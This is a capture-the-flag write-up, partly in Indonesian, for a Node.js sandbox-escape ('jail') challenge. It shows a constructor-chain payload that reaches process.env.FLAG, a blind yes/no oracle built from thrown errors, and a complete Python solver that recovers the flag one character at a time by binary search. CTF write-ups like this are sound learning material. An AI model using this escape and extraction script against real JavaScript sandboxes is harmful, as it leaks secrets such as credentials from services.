---
title: jail
category: misc
solved: 2026-10-25
written: 2026-10-26
challengeAuthor: lylera_
date: 2026-12-23
uid: solve:enghofsibrti
---

> Idk what kind of jail is this, perhaps it might be easy jail? (node)

## Penjelasan

The chall page gave us almost nothing besides its name, short desc, & an nc 103.152.242.90 27654. My first thought was basically, okay.. A jail? Then i noticed the (node) hint which suggested node.js → a runtime that executes javascript. So at least we had a direction? I started with nc 103.152.242.90 27654 and then the server replied like this

![nc ke server jail, muncul pesan sambutan](./assets/01.png)

And here’s where i got stuck for a bit. Normally, if i run javascript, i expect to see something useful but this server would only reply w 3 statuses:

- \[ok\] - submitted code finished without an uncaught exception
- \[err\] - submission caused an error
- \[timeout\] - it took too long

So even if we could somehow access the secret, how would we see it? Man js typing something that returns a string wouldn’t really print the string back to us soo that felt like a dead end at first. But then we started looking at the difference between a successful run & an error. We checked how the jail behaved w very simple javascript

![throw 1 dibalas \[err\], if(false)throw 1 dibalas \[ok\], if(true)throw 1 dibalas \[err\]](./assets/02.png)

Okayy waitttt this is where the challenge started making a little sense! In javascript, throw raises an exception → “make this code fail” and if statement only runs the code inside it when its condition is true. So basically if(condition)throw 1 means if my question is true, cause an error. That means we can make the server ans a yes/no question even tho it won’t display normal output! We got that figured out but where’s the flag? And what’s a jail anyway? As we did some research, we found that a javascript jail is basically a restricted environment where we can run some javascript but aren’t supposed to access sensitive stuff outside that environment. Because of the (node) clue, we looked at node.js. Node has something called process, which contains info about the running program. 1 part of it is process.env → in ctf, maybe the flag be stored in an environment variable such as process.env.FLAG ?? but that was js a hypothesis, and even if the flag lived there, it wont really let us access process directly, so we explored way of reaching it thru the javascript object system and we found this:

```js
this.constructor.constructor('return process')()
```

This was the expression that worked in this jail! Tbh at first idk what this is but eventually i understood that:

- This → reference to an object/context avail to our javascript expression
- .constructor → refers to the func used to construct that object
- Another .constructor → can lead to javascript’s func constructor
- (‘return process’) creates a new func whose body returns process
- The final () executes that newly created func

Its kinda related to the idea of

```js
Function('return process')()
```

We also tested access to node-related properties such as process.versions.node & process.cwd. Those completed with \[ok\], which supported that we had reached a usable node runtime object. Then we tried a more meaningful check, asking if the hidden flag started with the expected prefix:

```js
if(!this.constructor.constructor('return process')().env.FLAG.startsWith('SCH26{'))throw 1
```

Result = \[ok\]. Now we can think more about ‘ can we reconstruct the flag by asking lots of questions?’ which is why we figured that maybe we can work with the number behind the character by using ASCII? In javascript,

```js
"j".charCodeAt(0)
```

Returns 106. This method charCodeAt(index) asks for the numeric code of a chara at a particular position. Indexes start at 0, so SCH26{ occupies indexes 0 thru 5 and the first unknown chara is at index 6. In our first extraction attempts, we used bitwise AND:

```js
if(!(this.constructor.constructor('return process.env.FLAG')().charCodeAt(6)&1))throw 1
```

& 1 asks whether the lowest binary bit is set, then we can ask with 2, 4, 8, 16, 32, & 64. Together, those 7 yes/no results give the ascii number. So by checking which bits are present, we can rebuild the number and convert it back into a letter, the earlier extraction recovered this partial prefix: SCH26{js_jail_or_py_jail_which_one_will_ → this was progress, but wasn’t a complete solve yet bc the connection eventually closed and manually checking bits for every chara was a bit exhausting lol. So we moved to an automatic python solver, and i asked deepseek to generate it for me hehe. Deepseek gave me the python code right away, which was great! But that doesn't mean it was 100% correct, when i tried to run it, it printed this:

```text
[*] Mulai dari prefix: 'SCH26{'
[*] Terhubung ke 103.152.242.90:20944
[+] index 6: '?'  =>  SCH26{?
[+] index 7: '_'  =>  SCH26{?_
[+] index 8: 'W'  =>  SCH26{?_W
[+] index 9: '_'  =>  SCH26{?_W_
...
[+] index 13: '\x1f'  =>  SCH26{?_W____
```

Why the hell is it not working cok ASTAGAA, we had to work out whether the javascript conditions were wrong, the search logic was wrong, or python was reading the wrong thing, and in the end we found what was causing this problem! Remember the greeting from the beginning?

```text
Welcome to the jail.
One line = one submission. Output is limited to [ok]/[err]/[timeout].
Ctrl-D / close the connection when you're done.
>
```

The welcome message itself contains \[ok\], \[err\], and \[timeout\]. The earlier version of the python reader searched the incoming bytes for those tokens without first removing the welcome banner LOL, so it accidentally treat the instructions in the greeting as if they were answers T–T so we fixed it and after this it worked!

![output solver mengambil flag satu karakter per index](./assets/03.png)

## Solver

```py title="solver.py"
#!/usr/bin/env python3

import socket
import time
import re
import json
from pathlib import Path

# ============ KONFIGURASI ============
HOST = "103.152.242.90"
PORT = 27654

FLAG_PREFIX = "SCH26{"
MAX_FLAG_LEN = 80
MAX_RETRIES = 20
TIMEOUT = 10

MAX_QUERIES_PER_CONN = 60
DELAY = 0.1

FLAG_EXPR = "this.constructor.constructor('return process.env.FLAG')()"

SAVE_FILE = Path("jail_progress.txt")
# =====================================


class CTFClient:
    def __init__(self, host, port, timeout=10):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.sock = None
        self.buf = b""
        self.query_count = 0
        self.connect()

    def connect(self):
        self.close()

        self.sock = socket.create_connection(
            (self.host, self.port),
            timeout=self.timeout
        )
        self.sock.settimeout(self.timeout)

        self.buf = b""
        self.query_count = 0

        # FIX: baca dan buang banner sebelum mengirim query
        while b"> " not in self.buf:
            chunk = self.sock.recv(4096)

            if not chunk:
                raise ConnectionError(
                    "Connection closed during banner"
                )

            self.buf += chunk

        self.buf = self.buf.split(b"> ", 1)[1]

    def _read_until_prompt(self):
        while True:
            match = re.search(
                rb"\[(ok|err|timeout)\]",
                self.buf
            )

            if match:
                status = match.group(1).decode()
                self.buf = self.buf[match.end():]

                if status == "timeout":
                    raise ConnectionError("Jail timeout")

                return status

            chunk = self.sock.recv(4096)

            if not chunk:
                raise ConnectionError("Connection closed")

            self.buf += chunk

    def send_check(self, js_code):
        if self.sock is None:
            raise ConnectionError("Socket not connected")

        if self.query_count >= MAX_QUERIES_PER_CONN:
            raise ConnectionError(
                "Query limit reached, reconnecting"
            )

        payload = js_code.strip() + "\n"

        self.sock.sendall(payload.encode())
        self.query_count += 1

        status = self._read_until_prompt()

        time.sleep(DELAY)

        return status == "ok"

    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass

        self.sock = None
        self.buf = b""


def js_string(s):
    return json.dumps(s)


def build_condition(index, op, value):
    return (
        f"if(!({FLAG_EXPR}.charCodeAt({index}) "
        f"{op} {value}))throw 1"
    )


def verify_prefix(client, prefix):
    condition = (
        f"if(!{FLAG_EXPR}.startsWith("
        f"{js_string(prefix)}))throw 1"
    )

    return client.send_check(condition)


def get_flag_char(client, index):
    lo, hi = 0, 127

    while lo < hi:
        mid = (lo + hi) // 2

        condition = build_condition(index, ">", mid)

        if client.send_check(condition):
            lo = mid + 1
        else:
            hi = mid

    code = lo

    # Verifikasi hasil binary search
    condition = build_condition(index, "==", code)

    if not client.send_check(condition):
        raise RuntimeError(
            f"Character verification failed at index {index}"
        )

    if not 32 <= code <= 126:
        raise RuntimeError(
            f"Invalid ASCII {code} at index {index}"
        )

    return chr(code)


def main():
    if SAVE_FILE.exists():
        flag = SAVE_FILE.read_text().strip()

        if not flag.startswith(FLAG_PREFIX):
            print("[!] Checkpoint tidak cocok.")
            return
    else:
        flag = FLAG_PREFIX

    print(f"[*] Mulai dari prefix: {flag!r}")

    client = None
    retries = 0

    try:
        while len(flag) < MAX_FLAG_LEN:
            index = len(flag)

            if client is None:
                try:
                    client = CTFClient(HOST, PORT, TIMEOUT)

                    print(
                        f"[*] Terhubung ke {HOST}:{PORT}"
                    )

                    if not verify_prefix(client, flag):
                        raise RuntimeError(
                            "Prefix tidak cocok dengan server!"
                        )

                    print("[+] Prefix verified")
                    retries = 0

                except RuntimeError as e:
                    print(f"[!] {e}")
                    break

                except (OSError, ConnectionError) as e:
                    print(f"[!] Connect gagal: {e}")

                    if client:
                        client.close()

                    client = None
                    retries += 1

                    if retries >= MAX_RETRIES:
                        break

                    time.sleep(1)
                    continue

            try:
                ch = get_flag_char(client, index)

            except (OSError, ConnectionError) as e:
                print(
                    f"[!] Koneksi putus di index {index}: {e}"
                )

                client.close()
                client = None

                retries += 1

                if retries >= MAX_RETRIES:
                    print("[!] Terlalu banyak reconnect.")
                    break

                time.sleep(1)
                continue

            except Exception as e:
                print(f"[!] Error index {index}: {e}")
                break

            flag += ch

            SAVE_FILE.write_text(flag)

            print(
                f"[+] index {index}: {ch!r} => {flag}",
                flush=True
            )

            if ch == "}":
                print("\n" + "=" * 60)
                print("[FLAG]", flag)
                print("=" * 60)
                return

    finally:
        if client:
            client.close()

    print(f"\n[*] Progress terakhir: {flag}")


if __name__ == "__main__":
    main()
```

Flag : SCH26{js_jail_or_py_jail_which_one_will_you_ch00se_c88a8cbea7}
